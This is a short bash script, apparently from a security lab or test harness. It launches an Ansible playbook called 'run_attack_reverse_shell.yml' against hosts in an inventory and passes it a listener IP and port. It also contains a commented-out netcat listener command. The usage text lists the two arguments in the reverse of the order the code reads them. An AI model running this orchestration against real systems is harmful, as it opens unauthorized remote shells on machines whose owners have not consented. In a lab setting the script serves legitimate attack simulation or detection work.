#! /bin/bash

set -e

###
### COLOURS
###

BRED='\033[1;31m' # bold red
BGREEN='\033[1;32m' # bold green
BYELL='\033[1;33m' # bold yellow
BON='\033[1m' # bold
BOFF='\033[21m' # default intensity
RST='\033[0m' # reset colour

if [ -z "$1" ] || [ -z "$2" ]; then

   echo "usage: $0 LISTENER_PORT [LISTENER_IP]"
   echo -e "  LISTENER_IP: ip address to use for running listener"
   echo -e "  LISTENER_PORT: tcp port to listen on"
   exit 1
fi

if [ -z "$VM_USER_KEY" ]; then
   echo "Error: VM_USER_KEY is not set. Have you run ./setup.sh?"
   exit 1
fi

LISTENER_IP="$1"
LISTENER_PORT="$2"
CONTAINER_SSH_KEY="$VM_USER_KEY"

SCREEN_BIN="$(which screen)"
if [ -z "$SCREEN_BIN" ]; then
   echo "Missing dependency: please install GNU screen and add it to your PATH."
   exit 1
fi

echo -e "${BYELL}Starting listener in a detached session${RST}"
#$SCREEN_BIN -d -m nc -nlvp "$LISTENER_PORT"
read -n 1 -s -r -p "Please start a listener on port $LISTENER_PORT, then press any key to continue"

echo -e "${BYELL}Running attack playbook${RST}"

ansible-playbook -i ansible/hosts \
    --private-key "$CONTAINER_SSH_KEY" \
    --ssh-common-args="-o IdentitiesOnly=yes" \
    --ask-become \
    --extra-vars="reverse_shell_ip=$LISTENER_IP" \
    --extra-vars="reverse_shell_port=$LISTENER_PORT" \
    ansible/run_attack_reverse_shell.yml

#echo -e "${BYELL}Attaching to session in foreground${RST}"
#$SCREEN_BIN -R
